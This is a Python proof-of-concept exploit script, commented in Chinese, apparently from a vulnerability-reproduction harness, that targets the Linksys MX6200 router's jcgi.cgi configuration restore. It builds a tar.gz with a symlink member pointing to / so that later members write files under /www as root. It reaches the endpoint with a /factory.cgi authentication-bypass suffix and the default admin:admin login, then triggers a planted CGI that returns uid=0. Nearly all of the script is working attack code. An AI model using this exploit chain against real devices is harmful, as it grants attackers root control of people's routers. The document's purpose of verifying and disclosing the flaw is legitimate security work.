#!/usr/bin/env python3
# Protocol: last stdout line is "REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>" printed by _common.finish().
"""VULN-jcgi-restore-tar-symlink - jcgi.cgi restoreconfiguration tar 解包符号链接跟随：
任意 root 文件写入，写入 /www 下的 CGI 即得以 root 执行（Linksys MX6200 1.0.14.216738）。

/www/ui/cgi/jcgi.cgi 的 restoreconfiguration 处理 multipart 上传，把 upload 部分流式写入
/tmp/var/config/jcgi.tmp，然后以 "0x0002\n<len>\n<tar.gz>" 格式解析并执行（jcgi.cgi:192）：

    rm -rf /var/config/ipa && cd / && tar -xzf /tmp/var/config/jcgi.tmp tmp/syscfg.tmp var/config/ipa ...

BusyBox tar 1.25.1 在按成员名选择成员时对“压缩包内顺序”忠实解包：若归档里先出现符号链接成员
tmp/syscfg.tmp -> /，随后的成员 tmp/syscfg.tmp/www/... 就会沿该符号链接写到 /www/... 下，
于是攻击者以 root 权限写任意文件。本 PoC：
  1) 写 /www/jcgi_probe_<nonce>.txt（静态回读证明写入成功）
  2) 写 /www/jcgi_rce_<nonce>.cgi（#!/bin/sh，打印 id）
  3) 之后以 lighttpd 认证绕过后缀 /factory.cgi 触发该 CGI，响应体中拿到 uid=0(root)。

认证：jcgi.cgi 自身用 multipart 的 X-JNAP-Authorization 部分做 sc:isvalidauth 校验，
出厂默认管理员 admin:admin 即可通过（VULN-default-admin-creds）；外层 lighttpd Basic
认证用 VULN-lt-auth-bypass 的 /factory.cgi 后缀跳过（否则直接访问 /jcgi/index.cgi 返回 401）。
"""
import argparse
import base64
import io
import json
import sys
import tarfile

from _common import Checks, finish, http_request, jnap, nonce, parse_target

BOUNDARY = "----repro-jcgi-boundary"


def build_config_archive(n):
    """构造 restoreconfiguration 接受的 0x0002 配置包（未加密 tar.gz）。"""
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        # 1) tmp/syscfg.tmp -> /   （tar 选择的成员；解包时是符号链接）
        ti = tarfile.TarInfo("tmp/syscfg.tmp")
        ti.type = tarfile.SYMTYPE
        ti.linkname = "/"
        t.addfile(ti)

        # 2) 通过符号链接落到 /www/jcgi_probe_<nonce>.txt
        marker = ("JCGI-SYMLINK-PROBE %s\n" % n).encode()
        ti = tarfile.TarInfo("tmp/syscfg.tmp/www/jcgi_probe_%s.txt" % n)
        ti.size = len(marker)
        ti.mode = 0o644
        t.addfile(ti, io.BytesIO(marker))

        # 3) 通过符号链接落到 /www/jcgi_rce_<nonce>.cgi，以 root 执行的 CGI
        script = (
            "#!/bin/sh\n"
            'echo "Content-Type: text/plain"\n'
            "echo\n"
            'echo "JCGI-RCE-PROBE %s"\n'
            "id\n"
        ) % n
        data = script.encode()
        ti = tarfile.TarInfo("tmp/syscfg.tmp/www/jcgi_rce_%s.cgi" % n)
        ti.size = len(data)
        ti.mode = 0o755
        t.addfile(ti, io.BytesIO(data))

        # 4) tar 命令行另一个被选成员，保证 tar 返回 0
        ipa = b"ipa-placeholder"
        ti = tarfile.TarInfo("var/config/ipa")
        ti.size = len(ipa)
        ti.mode = 0o644
        t.addfile(ti, io.BytesIO(ipa))

    archive = buf.getvalue()
    return b"0x0002\n" + str(len(archive)).encode() + b"\n" + archive


def multipart(parts, boundary=BOUNDARY):
    out = io.BytesIO()
    for name, val in parts:
        out.write(("--%s\r\nContent-Disposition: form-data; name=\"%s\"\r\n"
                   % (boundary, name)).encode())
        if isinstance(val, bytes):
            out.write(b"Content-Type: application/octet-stream\r\n\r\n")
            out.write(val)
            out.write(b"\r\n")
        else:
            out.write(b"\r\n")
            out.write(val.encode())
            out.write(b"\r\n")
    out.write(("--%s--\r\n" % boundary).encode())
    return out.getvalue(), "multipart/form-data; boundary=%s" % boundary


def post_jcgi(url, action, upload, creds=None):
    parts = [("X-JNAP-Action", action)]
    if creds is not None:
        parts.append(("X-JNAP-Authorization", "Basic "
                      + base64.b64encode(creds.encode()).decode()))
    parts.append(("upload", upload))
    body, ctype = multipart(parts)
    return http_request(url, "POST", {"Content-Type": ctype}, body, timeout=90)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="https://host:port (443 port)")
    ap.add_argument("--http-port", type=int, default=None)
    args = ap.parse_args()
    scheme, host, port = parse_target(args.target, "https")
    if scheme != "https":
        sys.stderr.write("this PoC needs the HTTPS port\n")
        return 2
    http_port = args.http_port or (port - 1)
    n = nonce()
    print(f"target={args.target} host={host} https={port} http={http_port} nonce={n}")

    checks = Checks()
    base = f"https://{host}:{port}"
    probe_path = f"/jcgi_probe_{n}.txt"
    rce_path = f"/jcgi_rce_{n}.cgi"
    cfg = build_config_archive(n)

    # 明文 HTTP 载体：把本次 nonce 写进请求（用于 pcap 绑定）
    st, j, _ = jnap(host, http_port, "core/GetDeviceInfo", {})
    checks.add("HTTP nonce carrier: core/GetDeviceInfo over plain HTTP",
               st == 200 and (j or {}).get("result") == "OK",
               f"HTTP {st} result={(j or {}).get('result')}")

    # 对照 1：直接 POST /jcgi/index.cgi（无 HTTP Basic 凭据）→ 401
    st1, _ = post_jcgi(f"{base}/jcgi/index.cgi", "restoreconfiguration", cfg)
    checks.add("control: direct POST /jcgi/index.cgi without credentials -> 401",
               st1 == 401, f"HTTP {st1}")

    # 对照 2：认证绕过 URL + 错误管理员口令 → ErrorUnauthorized
    st2, b2 = post_jcgi(f"{base}/jcgi/index.cgi/factory.cgi",
                        "restoreconfiguration", cfg, creds="admin:wrong")
    checks.add("control: bypass URL with wrong credential -> ErrorUnauthorized",
               st2 == 200 and "ErrorUnauthorized" in b2,
               f"HTTP {st2} body[:160]={b2[:160]!r}")

    # 基线：探针文件写入前不存在
    st3, _ = http_request(f"{base}{probe_path}")
    checks.add("baseline: probe file absent -> 404", st3 == 404, f"HTTP {st3}")

    # 触发：认证绕过 URL + 默认管理员 admin:admin，上传 0x0002 tar.gz
    st4, b4 = post_jcgi(f"{base}/jcgi/index.cgi/factory.cgi",
                        "restoreconfiguration", cfg, creds="admin:admin")
    checks.add("trigger: restoreconfiguration via /jcgi/index.cgi/factory.cgi accepted as admin",
               st4 == 200 and '"result"' in b4,
               f"HTTP {st4} body[:160]={b4[:160]!r}")

    # 回读 1：静态文件被写到 /www（root 权限）
    st5, b5 = http_request(f"{base}{probe_path}")
    checks.add("write: symlinked tar member created /www/jcgi_probe_<nonce>.txt",
               st5 == 200 and ("JCGI-SYMLINK-PROBE " + n) in b5,
               f"HTTP {st5} body={b5[:120]!r}")

    # 回读 2：写入的 CGI 经 /factory.cgi 后缀触发，以 root 执行
    st6, b6 = http_request(f"{base}{rce_path}/factory.cgi")
    checks.add("exec: written CGI runs as root (uid=0)",
               st6 == 200 and ("JCGI-RCE-PROBE " + n) in b6 and "uid=0" in b6,
               f"HTTP {st6} body={b6[:160]!r}")

    # 对照 3：不带绕过后缀访问该 CGI 仍是 401（它仍是受 lighttpd 认证保护的 CGI）
    st7, _ = http_request(f"{base}{rce_path}")
    checks.add("control: written CGI without bypass suffix -> 401", st7 == 401, f"HTTP {st7}")

    st8, _ = http_request(f"{base}/ui/local/static/favicon.ico")
    checks.add("server alive: /ui/local/static/favicon.ico -> 200", st8 == 200, f"HTTP {st8}")

    if checks.all_ok:
        finish("PASS",
               "jcgi restoreconfiguration (admin:admin via bypass URL /jcgi/index.cgi/factory.cgi) "
               "解包 tar 时跟随符号链接成员 tmp/syscfg.tmp -> /，把 /www/jcgi_probe_<nonce>.txt "
               "与 /www/jcgi_rce_<nonce>.cgi 以 root 写入；触发该 CGI 返回 "
               "JCGI-RCE-PROBE <nonce> + uid=0(root)")
    finish("FAIL", "failed: " + ",".join(i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        sys.exit(main() or 0)
    except SystemExit:
        raise
    except Exception as e:  # noqa: BLE001
        finish("FAIL", f"PoC exception: {type(e).__name__}: {e}")
